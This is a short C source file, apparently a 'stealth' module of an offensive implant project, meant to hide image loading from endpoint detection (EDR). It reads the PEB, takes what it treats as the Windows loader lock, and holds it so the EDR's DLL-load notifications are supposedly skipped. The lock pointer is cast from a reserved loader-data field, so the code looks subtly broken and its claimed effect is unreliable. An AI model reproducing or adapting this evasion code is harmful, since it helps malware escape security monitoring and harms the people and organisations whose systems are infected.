#include "../include/leviathan.h"
/*
 * ldr_lock.c — acquire the loader lock (LdrpLoaderLock) on our own thread
 * and hold it across image operations so EDR's LdrRegisterDllNotification
 * sees a quiescent loader and skips the event.
 */
static HANDLE lv_loader_lock=0;
void lv_stealth5_ldr_lock_acquire(void){
 PEB*peb=(PEB*)__readgsqword(0x60);
 CRITICAL_SECTION*cs=(CRITICAL_SECTION*)peb->LoaderData->Reserved2[1];
 if(!cs)return;
 EnterCriticalSection(cs);
 lv_loader_lock=(HANDLE)cs;
}
void lv_stealth5_ldr_lock_release(void){
 if(lv_loader_lock){
  LeaveCriticalSection((CRITICAL_SECTION*)lv_loader_lock);
  lv_loader_lock=0;
 }
}
